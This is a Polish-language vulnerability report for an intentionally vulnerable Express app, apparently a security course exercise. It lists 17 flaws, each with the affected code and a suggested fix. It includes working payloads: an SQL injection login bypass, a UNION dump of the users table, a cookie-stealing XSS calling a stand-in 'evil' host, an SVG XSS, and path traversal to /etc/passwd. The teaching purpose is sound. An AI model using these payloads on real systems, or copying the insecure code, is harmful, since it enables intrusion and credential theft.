# Lista podatności (vulnerable/)

Mapowanie na **OWASP Top 10 2021** + odniesienia do **OWASP ASVS v4** i **CWE**.
17 zidentyfikowanych problemów — wystarczające na zakres zadania (min. 8–10).

| # | Podatność | Lokalizacja | OWASP Top 10 2021 | CWE | Ryzyko |
|---|-----------|-------------|-------------------|-----|--------|
| 1 | SQL Injection w logowaniu | `routes/auth.js:14-16` | A03 Injection | CWE-89 | Krytyczne |
| 2 | SQL Injection w wyszukiwarce postów | `routes/posts.js:8-10` | A03 Injection | CWE-89 | Wysokie |
| 3 | Hasła w plain text | `seed.js`, `routes/auth.js:30-33`, `views/profile.ejs` | A02 Cryptographic Failures | CWE-256 / CWE-522 | Krytyczne |
| 4 | Mass Assignment (`is_admin` z formularza) | `routes/auth.js:28-33` | A04 Insecure Design / A08 | CWE-915 | Krytyczne |
| 5 | Stored XSS w komentarzach | `routes/posts.js:35-38`, `views/post.ejs:8` | A03 Injection | CWE-79 | Wysokie |
| 6 | Stored XSS w treści postu | `views/post.ejs:3` | A03 Injection | CWE-79 | Wysokie |
| 7 | Reflected XSS w wyszukiwarce | `views/posts.ejs:4,6` | A03 Injection | CWE-79 | Średnie |
| 8 | IDOR + ujawnienie hasła w profilu | `routes/users.js:6-10`, `views/profile.ejs` | A01 Broken Access Control | CWE-639 / CWE-200 | Krytyczne |
| 9 | Brak autoryzacji adminowej (każdy zalogowany może wszystko) | wszystkie POST-y | A01 Broken Access Control | CWE-862 | Wysokie |
| 10 | Insecure file upload (brak walidacji typu/rozmiaru, oryginalna nazwa) | `routes/files.js:11-16,21-25` | A04 Insecure Design / A05 | CWE-434 | Krytyczne |
| 11 | Path Traversal w `/files/download` | `routes/files.js:28-31` | A01 / A03 | CWE-22 | Krytyczne |
| 12 | Brak ochrony CSRF | wszystkie POST-y | A01 (related) | CWE-352 | Wysokie |
| 13 | Słaba konfiguracja sesji (twardy sekret, brak `httpOnly`/`secure`/`sameSite`) | `server.js:24-29` | A07 Auth Failures / A05 Misconfig | CWE-614 / CWE-1004 | Wysokie |
| 14 | Brak nagłówków bezpieczeństwa (CSP, HSTS, X-Content-Type-Options, Referrer-Policy, X-Frame-Options) | `server.js` (brak helmet) | A05 Security Misconfiguration | CWE-693 | Średnie |
| 15 | Verbose error handler — ujawnia stack trace i SQL | `server.js:51-55` | A05 / A09 | CWE-209 | Średnie |
| 16 | Brak rate limitingu / brute-force protection | `routes/auth.js` | A07 Auth Failures | CWE-307 | Wysokie |
| 17 | Brak walidacji wejścia (długość, typ, format) | wszędzie | A04 Insecure Design | CWE-20 | Średnie |

---

## Szczegóły

### 1. SQL Injection w logowaniu — `routes/auth.js:14-16`
```js
const sql = `SELECT * FROM users WHERE username='${username}' AND password='${password}'`;
```
Konkatenacja stringów. Payload `' OR '1'='1` w polu `username` i dowolne hasło → bypass.

**Fix kierunkowy:** `db.prepare('SELECT * FROM users WHERE username = ?').get(username)` + osobna weryfikacja hasha.

---

### 2. SQL Injection w wyszukiwarce postów — `routes/posts.js:8-10`
```js
const sql = `SELECT * FROM posts WHERE title LIKE '%${q}%' OR body LIKE '%${q}%' ORDER BY id DESC`;
```
Payload `' UNION SELECT id, username, password, email, '' FROM users --` ujawnia tabelę userów.

**Fix kierunkowy:** prepared statement z `?` i parametrem `'%' + q + '%'`.

---

### 3. Hasła w plain text
Tabela `users.password` przechowuje surowe hasła. `views/profile.ejs` je nawet wyświetla. `seed.js` wstawia plain text.

**Fix kierunkowy:** `bcrypt`/`argon2`, kolumna `password_hash`, nigdy nie zwracać do widoku.

---

### 4. Mass Assignment — `routes/auth.js:28-33`
Pole `is_admin` z body trafia bezpośrednio do INSERT. Atak: w formularzu rejestracji dodać `<input name="is_admin" value="1">` → admin.

**Fix kierunkowy:** allowlist pól (tylko `username`, `password`, `email`), `is_admin` ustawiać tylko z panelu admina.

---

### 5. Stored XSS w komentarzach — `views/post.ejs:8`
```ejs
<li><b><%- c.author %>:</b> <%- c.body %></li>
```
EJS `<%- %>` to **raw output**. Komentarz `<script>fetch('//evil/?c='+document.cookie)</script>` wykonuje się u każdego oglądającego post.

**Fix kierunkowy:** zmienić na `<%= %>` (auto-escape), dodatkowo CSP `script-src 'self'`.

---

### 6. Stored XSS w treści postu — `views/post.ejs:3`
Analogicznie `<%- post.body %>` — autor postu może wstrzyknąć JS oglądającym.

---

### 7. Reflected XSS w wyszukiwarce — `views/posts.ejs:4,6`
```ejs
<input name="q" value="<%- q %>" placeholder="szukaj">
...
<p>Wyniki dla: <%- q %></p>
```
URL: `/posts?q="><script>alert(1)</script>` → wykonanie JS.

---

### 8. IDOR + ujawnienie hasła w profilu — `routes/users.js`
`/users/2`, `/users/3`, … bez sprawdzenia, czy zalogowany może zobaczyć ten profil. Widok pokazuje hasło i flagę admina.

**Fix kierunkowy:** wymagać `req.session.user`, albo `req.session.user.id === id`, albo `is_admin`. Nie zwracać hasła nawet hashowanego.

---

### 9. Brak autoryzacji adminowej
Endpointy zmieniające stan sprawdzają tylko czy user jest zalogowany. Nie ma żadnej akcji "tylko admin", co przy mass assignmentcie z #4 daje ścieżkę do pełnej eskalacji.

**Fix kierunkowy:** middleware `requireAdmin`, macierz uprawnień, RBAC.

---

### 10. Insecure file upload — `routes/files.js:11-16,21-25`
- brak whitelisty MIME / rozszerzeń,
- brak limitu rozmiaru,
- zachowywana oryginalna nazwa (collisions, path traversal w nazwie),
- `/uploads` serwowane statycznie z web roota → wgrany `.html` z `<script>` zostanie zinterpretowany; przy nginx + PHP byłby executable.

**Atak:** wgraj `payload.svg` z `<script>alert(1)</script>` i otwórz `/uploads/payload.svg` → XSS w domenie aplikacji.

**Fix kierunkowy:** allowlist (`image/png`, `image/jpeg`), `multer` z `limits.fileSize`, generowana nazwa (UUID), katalog poza web rootem, serwowanie przez kontroler z `Content-Disposition: attachment` i `X-Content-Type-Options: nosniff`.

---

### 11. Path Traversal w `/files/download` — `routes/files.js:28-31`
```js
const filePath = path.join(__dirname, '..', 'uploads', name);
```
`/files/download?name=../../../../etc/passwd` → `path.join` redukuje `..` i ucieka z katalogu `uploads`.

**Fix kierunkowy:** `path.basename(name)` + sprawdzenie, że wynik `path.resolve` zaczyna się od katalogu uploads. Jeszcze lepiej: lookup po ID z bazy, fizyczna nazwa pochodzi z `files.stored_path`.

---

### 12. Brak ochrony CSRF
Żaden POST nie ma tokenu CSRF. Zalogowanego usera można zmusić do wykonania akcji (dodanie postu, upload) za pomocą strony zewnętrznej.

**Fix kierunkowy:** `csurf` (deprecated) lub własny token w sesji + ukryte pole w formularzu, `SameSite=Lax/Strict` na cookie sesji.

---

### 13. Słaba konfiguracja sesji — `server.js:24-29`
```js
session({
  secret: 'secret123',
  resave: true,
  saveUninitialized: true,
  cookie: { httpOnly: false, secure: false }
})
```
- twardo zakodowany sekret w repo,
- `httpOnly: false` → cookie czytelne z JS (XSS może je wykraść),
- brak `secure` (cookie leci po HTTP),
- brak `sameSite` (CSRF),
- `saveUninitialized: true` (niepotrzebne sesje dla anonów).

**Fix kierunkowy:** sekret z env, `httpOnly: true`, `secure: true` w prod, `sameSite: 'lax'`, `saveUninitialized: false`, regeneracja ID po loginie.

---

### 14. Brak nagłówków bezpieczeństwa
Brak `helmet`. Aplikacja nie ustawia: `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `X-Frame-Options` (clickjacking).

**Fix kierunkowy:** `app.use(helmet())` + dopasowana polityka CSP.

---

### 15. Verbose error handler — `server.js:51-55`
Zwraca stack trace i pole `err.sql`. Atakujący widzi strukturę kodu i zapytań.

**Fix kierunkowy:** w prod logować szczegóły, użytkownikowi zwracać generyczny komunikat.

---

### 16. Brak rate limitingu
`/login` i `/register` nie mają żadnego ogranicznika. Brute force `admin`/słownik haseł nieograniczony.

**Fix kierunkowy:** `express-rate-limit` per IP + per username, blokada po N nieudanych próbach.

---

### 17. Brak walidacji wejścia
`title`, `body`, `email`, nazwy plików — żadne pole nie ma walidacji długości/formatu. Możliwe DoS przez wielkie payloady, śmieci w bazie.

**Fix kierunkowy:** `joi`/`zod`/`express-validator`, limity długości, walidacja emaila, sanityzacja Unicode.
